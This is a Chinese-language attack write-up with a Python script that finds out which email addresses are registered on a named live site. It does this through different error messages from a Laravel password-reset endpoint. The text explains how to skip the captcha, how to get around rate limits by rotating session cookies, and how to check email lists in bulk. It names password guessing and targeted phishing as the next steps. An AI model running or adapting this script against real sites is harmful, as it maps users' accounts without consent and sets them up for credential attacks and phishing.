# Laravel 密码重置接口差异回显 ⇒ 账号存在性枚举

## 前置条件
- 目标为 Laravel + Sanctum（判据：`GET /sanctum/csrf-cookie` → 204，`Set-Cookie: XSRF-TOKEN=...; <app>_session=...`）。
- 无需任何账号。
- 请求为 JSON：`{"token","email","password","password_confirmation"}`，必须带 `X-XSRF-TOKEN`（cookie 值需 URL-decode）、`Origin`、`Referer`。
- 该接口未校验 `cf-turnstile-response`。实测同站 `/en/forgot-password`、`/en/account-deletion` 被 Turnstile 拦截，只有 `/en/reset-password` 裸奔 —— 先做这一步对比，能省掉解验证码。
- 节流：单 session 约 6 次 POST 后返回 `429 {"message":"Too Many Attempts."}`，per-session 计数，换 cookie 会话即恢复；实测 ≥2s/请求不会触发。

## 关键判据（同一伪造 token，只换邮箱）
| 邮箱状态 | HTTP | 响应 |
|---|---|---|
| 不存在 | 422 | `{"message":"We can't find a user with that email address.","errors":{"email":[...]}}` |
| 存在 | 422 | `{"message":"This password reset token is invalid.","errors":{"email":[...]}}` |
| token 为空 | 422 | `{"message":"The token field is required."}` |

先校验 token 必填、再查用户、最后验 token 有效性 —— 这就是分叉根源。用 `token=deadbeefdeadbeef...` 或 `token=a*64` 结果一致，说明与 token 内容无关。

## 复现脚本
```python
#!/usr/bin/env python3
# python3 laravel_reset_enum.py emails.txt
import sys, time, requests

BASE = "https://assetara.ai"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
EXIST_MSG = "This password reset token is invalid"
NOTEXIST_MSG = "We can't find a user"

def new_session():
    s = requests.Session()
    s.headers.update({"User-Agent": UA, "Accept": "application/json", "Origin": BASE})
    r = s.get(f"{BASE}/sanctum/csrf-cookie", timeout=15)
    r.raise_for_status()
    tok = requests.utils.unquote(s.cookies.get("XSRF-TOKEN", ""))
    if not tok:
        raise SystemExit("no XSRF-TOKEN, target is not Laravel/Sanctum or path changed")
    return s, tok

def probe(s, tok, email):
    return s.post(
        f"{BASE}/en/reset-password",
        json={"token": "FAKEtok999aaa", "email": email,
              "password": "Str0ng!Pass9", "password_confirmation": "Str0ng!Pass9"},
        headers={"X-XSRF-TOKEN": tok, "Referer": f"{BASE}/en/forgot-password"},
        timeout=15,
    )

def main():
    emails = [l.strip() for l in open(sys.argv[1]) if l.strip()]
    s = tok = None
    used = 0
    for e in emails:
        # 原生实现是第 6 次起 429，留一发余量
        if s is None or used >= 5:
            s, tok = new_session(); used = 0
        r = probe(s, tok, e); used += 1
        if r.status_code == 429:
            s, tok = new_session(); used = 1
            r = probe(s, tok, e)
        b = r.text
        if EXIST_MSG in b:
            tag = "EXISTS"
        elif NOTEXIST_MSG in b:
            tag = "NOT_EXIST"
        else:
            tag = f"OTHER_HTTP{r.status_code}"
        print(f"{tag}\t{e}\t{b[:120]}")
        time.sleep(2)

if __name__ == "__main__":
    main()
```

## 阴性对照与坑
- 必做对照：`admin@ / support@ / legal@ / info@ / hello@ / hr@ / careers@ / <品牌>.indonesia@` 等常见别名若全部回 `NOT_EXIST`，说明差异确实来自 users 表而非域名后缀/格式。本目标 24 个别名全 NOT_EXIST。
- 若所有邮箱都回同一条文案（例如统一回 "If that email exists we sent a link"），则该站已做泛化，oracle 不成立 —— 直接放弃这条路。
- 若 `/sanctum/csrf-cookie` 404 或无 XSRF-TOKEN，先确认是不是 Laravel；有些站改用无状态 API，需换其它存在性 oracle。
- 429 不要硬重试同一 session，一定是换 cookie；同 IP 未被封，只是会话计数。
- 重置 token 服务端真实校验：伪造 token 永远停在 422，不要把它当改密漏洞。

## 价值与后续
- 产出真实注册邮箱清单（含非公开用户），用于：口令强度验证（配合登录接口，注意另有自己的限速）→ 社工/定向钓鱼素材 → 找运营/客服/创始人之外的活跃账号。
- 属于「账号测绘」而非直接接管；改额度/积分/提现仍须真实登录会话与回读验证。
